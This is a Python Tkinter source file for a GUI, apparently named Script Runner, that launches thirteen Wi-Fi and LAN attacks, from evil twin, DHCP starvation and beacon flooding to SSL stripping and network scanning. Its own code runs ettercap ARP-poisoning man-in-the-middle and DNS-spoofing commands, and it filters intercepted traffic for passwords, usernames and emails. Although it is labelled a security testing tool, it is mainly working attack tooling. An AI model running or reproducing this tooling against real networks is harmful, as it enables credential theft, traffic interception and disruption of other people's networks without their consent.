import tkinter as tk
from tkinter import messagebox, scrolledtext, filedialog
import subprocess
import os
from datetime import datetime
import signal
import threading

# List of scripts with their corresponding numbers and descriptions
scripts = {
    1: "Wifi Password Attack",
    2: "BruteForce Attack",
    3: "Man-In-The-Middle Attack",
    4: "DNS Spoof Attack",
    5: "Evil Twin Attack (Fake AP)",
    6: "DHCP Starvation Attack",
    7: "Broadcast Storm Attack",
    8: "Flooding ARP Request with Spoofed MAC and IP",
    9: "Beacon Flooding Attack",
    10: "HTTP Downgrading Attack",
    11: "Passive Host Discovery",
    12: "Active Scan for Host Discovery",
    13: "Network Mapping",
}

# Mapping script numbers to their filenames
script_files = {
    1: "crack-password.py",
    2: "BruteForce.py",
    3: "MiTM.py",
    4: "DNS_Spoof.py",
    5: "Evil_Twin.py",
    6: "DHCP_Starvation.py",
    7: "Broadcast_Storm.py",
    8: "Flood_Spoofed_MAC_and_IP.py",
    9: "Beacon_Flooding.py",
    10: "SSLStrip.py",
    11: "passive_scan.py",
    12: "active_scan.py",
    13: "Network_mapping.py",
}

# Output directory for pcap files
output_directory = "output"
os.makedirs(output_directory, exist_ok=True)

# Function to generate output filename
def generate_output_filename(prefix):
    now = datetime.now()
    date_time = now.strftime("%Y%m%d_%H%M%S")
    return f"{prefix}_{date_time}.pcap"

# Global variable to keep track of the process
current_process = None

def run_in_thread(command, output_text):
    global current_process
    current_process = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, preexec_fn=os.setsid)

    def read_output(pipe):
        while True:
            line = pipe.readline()
            if not line:
                break
            output_text.insert(tk.END, line.decode('utf-8'))
            output_text.update()

    threading.Thread(target=read_output, args=(current_process.stdout,), daemon=True).start()
    threading.Thread(target=read_output, args=(current_process.stderr,), daemon=True).start()

def run_ettercap_and_filter(router_ip, output_text):
    log_file = "/tmp/temp.log"
    include_keywords = ["Password", "Username", "User", "password", "Pass", "pass", "email", "e-mail", "E-mail", "number", "name", "Name"]
    exclude_keywords = ["user-agent", "User-Agent"]
    output_file = generate_output_filename("MiTM")

    def cleanup():
        if os.path.exists(log_file):
            os.remove(log_file)

    ettercap_command = f"sudo ettercap -T -M arp:remote /{router_ip}// /// -w ./output/{output_file}"
    ettercap_process = subprocess.Popen(ettercap_command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

    output_text.insert(tk.END, f"Started MiTM attack: Refer ./output/{output_file} for detailed analysis\n")
    output_text.update()

    with open(log_file, 'wb') as log:
        try:
            for line in ettercap_process.stdout:
                log.write(line)
                log.flush()

                decoded_line = line.decode('utf-8')
                if any(keyword in decoded_line for keyword in include_keywords) and not any(keyword in decoded_line for keyword in exclude_keywords):
                    output_text.insert(tk.END, decoded_line.strip() + "\n")
                    output_text.update()

            ettercap_process.wait()
            output_text.insert(tk.END, f"Capture file has been saved to ./output/{output_file}\n")
            output_text.update()

        except KeyboardInterrupt:
            output_text.insert(tk.END, "\nScript terminated by user.\n")
            output_text.update()
            cleanup()
            os.kill(ettercap_process.pid, signal.SIGTERM)

        except Exception as e:
            output_text.insert(tk.END, f"An unexpected error occurred: {e}\n")
            output_text.update()
            cleanup()

def run_dns_spoof(router_ip, output_text):
    log_file = "/tmp/temp.log"
    include_keywords = ["hackerupdate.com"]
    output_file = generate_output_filename("DNS_Spoof")

    def cleanup():
        if os.path.exists(log_file):
            os.remove(log_file)

    ettercap_command = f"sudo ettercap -T -q -i wlan0 -P dns_spoof -M arp /{router_ip}// /// -w ./output/{output_file}"
    ettercap_process = subprocess.Popen(ettercap_command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

    output_text.insert(tk.END, f"Started DNS Spoofing attack: Refer ./output/{output_file} for detailed analysis\n")
    output_text.update()

    with open(log_file, 'wb') as log:
        try:
            for line in ettercap_process.stdout:
                log.write(line)
                log.flush()

                decoded_line = line.decode('utf-8')
                if any(keyword in decoded_line for keyword in include_keywords):
                    output_text.insert(tk.END, decoded_line.strip() + "\n")
                    output_text.update()

            ettercap_process.wait()
            output_text.insert(tk.END, f"Capture file has been saved to ./output/{output_file}\n")
            output_text.update()

        except KeyboardInterrupt:
            output_text.insert(tk.END, "\nScript terminated by user.\n")
            output_text.update()
            cleanup()
            os.kill(ettercap_process.pid, signal.SIGTERM)

        except Exception as e:
            output_text.insert(tk.END, f"An unexpected error occurred: {e}\n")
            output_text.update()
            cleanup()

def run_dhcp_starvation(interface, output_text):
    script_name = script_files.get(6, "")
    if script_name:
        try:
            command = ["sudo", "python3", script_name, interface]
            run_in_thread(command, output_text)
            output_text.insert(tk.END, f"Started DHCP Starvation attack.\n")
        except KeyboardInterrupt:
            output_text.insert(tk.END, "\nDHCP Starvation attack terminated by user.\n")
            output_text.update()

def run_broadcast_storm(spoofed_ip, payload_length, port, output_text):
    script_name = script_files.get(7, "")
    if script_name:
        command = ["sudo", "python3", script_name, spoofed_ip, payload_length, port]
        run_in_thread(command, output_text)
        output_text.insert(tk.END, f"Started Broadcast Storm attack.\n")

def run_flooding_arp(interface, target_ip, output_text):
    script_name = script_files.get(8, "")
    if script_name:
        command = ["sudo", "python3", script_name, interface, target_ip]
        run_in_thread(command, output_text)
        output_text.insert(tk.END, f"Started Flooding ARP Request attack.\n")

def run_beacon_flooding(interface, ssid_list, output_text):
    script_name = script_files.get(9, "")
    if script_name:
        command = ["sudo", "python3", script_name, interface, ssid_list]
        run_in_thread(command, output_text)
        output_text.insert(tk.END, f"Started Beacon Flooding attack.\n")

def run_http_downgrade(target_ip, router_ip, output_text):
    script_name = script_files.get(10, "")
    if script_name:
        command = ["sudo", "python3", script_name, target_ip, router_ip]
        run_in_thread(command, output_text)
        output_text.insert(tk.END, f"Started HTTP Downgrading attack.\n")

def run_passive_host_discovery(router_ip, output_text):
    script_name = script_files.get(11, "")
    if script_name:
        command = ["sudo", "python3", script_name, router_ip]
        run_in_thread(command, output_text)
        output_text.insert(tk.END, f"Started Passive Host Discovery.\n")

def run_active_scan(router_ip, output_text):
    script_name = script_files.get(12, "")
    if script_name:
        command = ["sudo", "python3", script_name, router_ip]
        run_in_thread(command, output_text)
        output_text.insert(tk.END, f"Started Active Scan for Host Discovery.\n")

def run_network_mapping(interface, output_text):
    script_name = script_files.get(13, "")
    if script_name:
        command = ["sudo", "python3", script_name, interface]
        run_in_thread(command, output_text)
        output_text.insert(tk.END, f"Started Network Mapping.\n")

def run_scripts(selected_scripts, router_ip, output_text, ssid, brute_force_file, fake_ssid, fake_channel, fake_password, interface, spoofed_ip, payload_length, port, target_ip, ssid_list):
    try:
        for script_number in selected_scripts:
            if script_number == 3:  # Man-In-The-Middle Attack
                run_ettercap_and_filter(router_ip, output_text)
            elif script_number == 4:  # DNS Spoofing Attack
                run_dns_spoof(router_ip, output_text)
            elif script_number == 1:  # Wifi Password Attack
                script_name = script_files.get(script_number, "")
                if script_name:
                    command = ["sudo", "python3", script_name, ssid]
                    run_in_thread(command, output_text)
            elif script_number == 2:  # BruteForce Attack
                script_name = script_files.get(script_number, "")
                if script_name and brute_force_file:
                    command = ["sudo", "python3", script_name, brute_force_file]
                    run_in_thread(command, output_text)
            elif script_number == 5:  # Evil Twin Attack
                script_name = script_files.get(script_number, "")
                if script_name:
                    command = ["sudo", "python3", script_name, fake_ssid, fake_channel, fake_password]
                    run_in_thread(command, output_text)
            elif script_number == 6:  # DHCP Starvation Attack
                run_dhcp_starvation(interface, output_text)
            elif script_number == 7:  # Broadcast Storm Attack
                run_broadcast_storm(spoofed_ip, payload_length, port, output_text)
            elif script_number == 8:  # Flooding ARP Request Attack
                run_flooding_arp(interface, target_ip, output_text)
            elif script_number == 9:  # Beacon Flooding Attack
                run_beacon_flooding(interface, ssid_list, output_text)
            elif script_number == 10:  # HTTP Downgrading Attack
                run_http_downgrade(target_ip, router_ip, output_text)
            elif script_number == 11:  # Passive Host Discovery
                run_passive_host_discovery(router_ip, output_text)
            elif script_number == 12:  # Active Scan for Host Discovery
                run_active_scan(router_ip, output_text)
            elif script_number == 13:  # Network Mapping
                run_network_mapping(interface, output_text)

        messagebox.showinfo("Info", "Scripts executed successfully.")

    except Exception as e:
        messagebox.showerror("Error", f"An error occurred: {e}")
        print(f"Error: {e}")

def stop_attack():
    global current_process
    if current_process:
        os.killpg(os.getpgid(current_process.pid), signal.SIGINT)
        current_process = None
        try:
            # Add cleanup command here only for the required options
            interface = interface_entry.get()
            selected_scripts = [key for key, value in script_checkboxes.items() if value.get() == 1]
            if 3 in selected_scripts or 4 in selected_scripts or 5 in selected_scripts or 9 in selected_scripts:
                cleanup_command = ["sudo", "airmon-ng", "stop", f"{interface}mon"]
                subprocess.run(cleanup_command, check=True)
        except subprocess.CalledProcessError as e:
            print(f"Cleanup error: {e}")
        messagebox.showinfo("Info", "Attack stopped successfully and cleanup done.")

def show_app_info():
    messagebox.showinfo("About", "This tool is designed to do an end-to-end security testing on WiFi device.")

def show_author_info():
    author_text = "{Developed By:}\nPurushothaman Govindasamy"
    author_window = tk.Toplevel(root)
    author_window.title("Author")
    # Split the text to handle bold and normal parts
    bold_part, normal_part = author_text.split('\n', 1)
    label_bold = tk.Label(author_window, text=bold_part.strip('{}'), font=("Helvetica", 10, "bold"))
    label_bold.pack(padx=10, pady=5)
    label_normal = tk.Label(author_window, text=normal_part, font=("Helvetica", 10))
    label_normal.pack(padx=10, pady=5)

def browse_file(entry, filetypes):
    file_path = filedialog.askopenfilename(filetypes=filetypes)
    entry.delete(0, tk.END)
    entry.insert(0, file_path)

def toggle_input_fields():
    ssid_label.pack_forget()
    ssid_entry.pack_forget()
    brute_force_file_label.pack_forget()
    brute_force_file_frame.pack_forget()
    router_ip_label.pack_forget()
    router_ip_entry.pack_forget()
    fake_ssid_label.pack_forget()
    fake_ssid_entry.pack_forget()
    fake_channel_label.pack_forget()
    fake_channel_entry.pack_forget()
    fake_password_label.pack_forget()
    fake_password_entry.pack_forget()
    interface_label.pack_forget()
    interface_entry.pack_forget()
    spoofed_ip_label.pack_forget()
    spoofed_ip_entry.pack_forget()
    payload_length_label.pack_forget()
    payload_length_entry.pack_forget()
    port_label.pack_forget()
    port_entry.pack_forget()
    target_ip_label.pack_forget()
    target_ip_entry.pack_forget()
    ssid_list_label.pack_forget()
    ssid_list_frame.pack_forget()

    if script_checkboxes[1].get() == 1:
        ssid_label.pack()
        ssid_entry.pack(pady=5)
    elif script_checkboxes[2].get() == 1:
        brute_force_file_label.pack()
        brute_force_file_frame.pack(pady=5)
    elif script_checkboxes[3].get() == 1 or script_checkboxes[4].get() == 1 or script_checkboxes[11].get() == 1 or script_checkboxes[12].get() == 1:
        router_ip_label.pack()
        router_ip_entry.pack(pady=5)
    elif script_checkboxes[5].get() == 1:
        fake_ssid_label.pack()
        fake_ssid_entry.pack(pady=5)
        fake_channel_label.pack()
        fake_channel_entry.pack(pady=5)
        fake_password_label.pack()
        fake_password_entry.pack(pady=5)
    elif script_checkboxes[6].get() == 1 or script_checkboxes[13].get() == 1:
        interface_label.pack()
        interface_entry.pack(pady=5)
    elif script_checkboxes[7].get() == 1:
        spoofed_ip_label.pack()
        spoofed_ip_entry.pack(pady=5)
        payload_length_label.pack()
        payload_length_entry.pack(pady=5)
        port_label.pack()
        port_entry.pack(pady=5)
    elif script_checkboxes[8].get() == 1:
        interface_label.pack()
        interface_entry.pack(pady=5)
        target_ip_label.pack()
        target_ip_entry.pack(pady=5)
    elif script_checkboxes[9].get() == 1:
        interface_label.pack()
        interface_entry.pack(pady=5)
        ssid_list_label.pack()
        ssid_list_frame.pack(pady=5)
    elif script_checkboxes[10].get() == 1:
        target_ip_label.pack()
        target_ip_entry.pack(pady=5)
        router_ip_label.pack()
        router_ip_entry.pack(pady=5)

# Create the main window
root = tk.Tk()
root.title("Script Runner")

def start_scripts():
    selected_scripts = [key for key, value in script_checkboxes.items() if value.get() == 1]
    router_ip = router_ip_entry.get()
    ssid = ssid_entry.get()
    brute_force_file = brute_force_file_entry.get()
    fake_ssid = fake_ssid_entry.get()
    fake_channel = fake_channel_entry.get()
    fake_password = fake_password_entry.get()
    interface = interface_entry.get()
    spoofed_ip = spoofed_ip_entry.get()
    payload_length = payload_length_entry.get()
    port = port_entry.get()
    target_ip = target_ip_entry.get()
    ssid_list = ssid_list_entry.get()

    if not selected_scripts:
        messagebox.showwarning("Warning", "Please select at least one script to run.")
        return

    if 1 in selected_scripts and not ssid:
        messagebox.showwarning("Warning", "Please enter SSID for Wifi Password Attack.")
        return

    if 2 in selected_scripts and not brute_force_file:
        messagebox.showwarning("Warning", "Please select a file for BruteForce Attack.")
        return

    if (3 in selected_scripts or 4 in selected_scripts or 11 in selected_scripts or 12 in selected_scripts) and not router_ip:
        messagebox.showwarning("Warning", "Please enter Router IP for the selected attack.")
        return

    if 5 in selected_scripts and (not fake_ssid or not fake_channel or not fake_password):
        messagebox.showwarning("Warning", "Please enter SSID, Channel, and Password for Evil Twin Attack.")
        return

    if 6 in selected_scripts and not interface:
        messagebox.showwarning("Warning", "Please enter Interface for DHCP Starvation Attack.")
        return

    if 7 in selected_scripts and (not spoofed_ip or not payload_length or not port):
        messagebox.showwarning("Warning", "Please enter Spoofed IP, Payload Length, and Port for Broadcast Storm Attack.")
        return

    if 8 in selected_scripts and (not interface or not target_ip):
        messagebox.showwarning("Warning", "Please enter Interface and Target IP for Flooding ARP Request Attack.")
        return

    if 9 in selected_scripts and (not interface or not ssid_list):
        messagebox.showwarning("Warning", "Please enter Interface and SSID List for Beacon Flooding Attack.")
        return

    if 10 in selected_scripts and (not target_ip or not router_ip):
        messagebox.showwarning("Warning", "Please enter Target IP and Router IP for HTTP Downgrading Attack.")
        return

    if 13 in selected_scripts and not interface:
        messagebox.showwarning("Warning", "Please enter Interface for Network Mapping.")
        return

    output_text.delete(1.0, tk.END)
    threading.Thread(target=run_scripts, args=(selected_scripts, router_ip, output_text, ssid, brute_force_file, fake_ssid, fake_channel, fake_password, interface, spoofed_ip, payload_length, port, target_ip, ssid_list), daemon=True).start()

# Create Checkbuttons for each script
script_checkboxes = {}
for key, description in scripts.items():
    script_checkboxes[key] = tk.IntVar()
    checkbox = tk.Checkbutton(root, text=description, variable=script_checkboxes[key], onvalue=1, offvalue=0, command=toggle_input_fields)
    checkbox.pack(anchor=tk.W)

router_ip_label = tk.Label(root, text="Router IP:")
router_ip_entry = tk.Entry(root)

ssid_label = tk.Label(root, text="SSID:")
ssid_entry = tk.Entry(root)

brute_force_file_label = tk.Label(root, text="Wi-Fi Handshake File:")
brute_force_file_frame = tk.Frame(root)
brute_force_file_entry = tk.Entry(brute_force_file_frame)
brute_force_file_button = tk.Button(brute_force_file_frame, text="Browse", command=lambda: browse_file(brute_force_file_entry, [("Capture files", "*.pcap *.cap"), ("Text files", "*.txt")]))
brute_force_file_entry.pack(side=tk.LEFT, padx=5)
brute_force_file_button.pack(side=tk.LEFT)

fake_ssid_label = tk.Label(root, text="Fake SSID:")
fake_ssid_entry = tk.Entry(root)

fake_channel_label = tk.Label(root, text="Fake Channel:")
fake_channel_entry = tk.Entry(root)

fake_password_label = tk.Label(root, text="Password:")
fake_password_entry = tk.Entry(root)

interface_label = tk.Label(root, text="Interface(eg:wlan0):")
interface_entry = tk.Entry(root)

spoofed_ip_label = tk.Label(root, text="Spoofed IP:")
spoofed_ip_entry = tk.Entry(root)

payload_length_label = tk.Label(root, text="Payload Length:")
payload_length_entry = tk.Entry(root)

port_label = tk.Label(root, text="Port:")
port_entry = tk.Entry(root)

target_ip_label = tk.Label(root, text="Target IP:")
target_ip_entry = tk.Entry(root)

ssid_list_label = tk.Label(root, text="SSID List:")
ssid_list_frame = tk.Frame(root)
ssid_list_entry = tk.Entry(ssid_list_frame)
ssid_list_button = tk.Button(ssid_list_frame, text="Browse", command=lambda: browse_file(ssid_list_entry, [("Text files", "*.txt")]))
ssid_list_entry.pack(side=tk.LEFT, padx=5)
ssid_list_button.pack(side=tk.LEFT)

output_text = scrolledtext.ScrolledText(root, width=80, height=20)
output_text.pack(padx=10, pady=10)

start_button = tk.Button(root, text="Run Script", command=start_scripts)
start_button.pack(pady=10)

stop_button = tk.Button(root, text="Stop Attack", command=stop_attack)
stop_button.pack(pady=5)

menubar = tk.Menu(root)
root.config(menu=menubar)

file_menu = tk.Menu(menubar, tearoff=False)
menubar.add_cascade(label="File", menu=file_menu)
file_menu.add_command(label="Exit", command=root.quit)

author_menu = tk.Menu(menubar, tearoff=False)
menubar.add_cascade(label="Info", menu=author_menu)
author_menu.add_command(label="About", command=show_app_info)
author_menu.add_command(label="Author", command=show_author_info)

def on_close():
    root.destroy()
    print("Master script stopped.")

root.protocol("WM_DELETE_WINDOW", on_close)
root.mainloop()
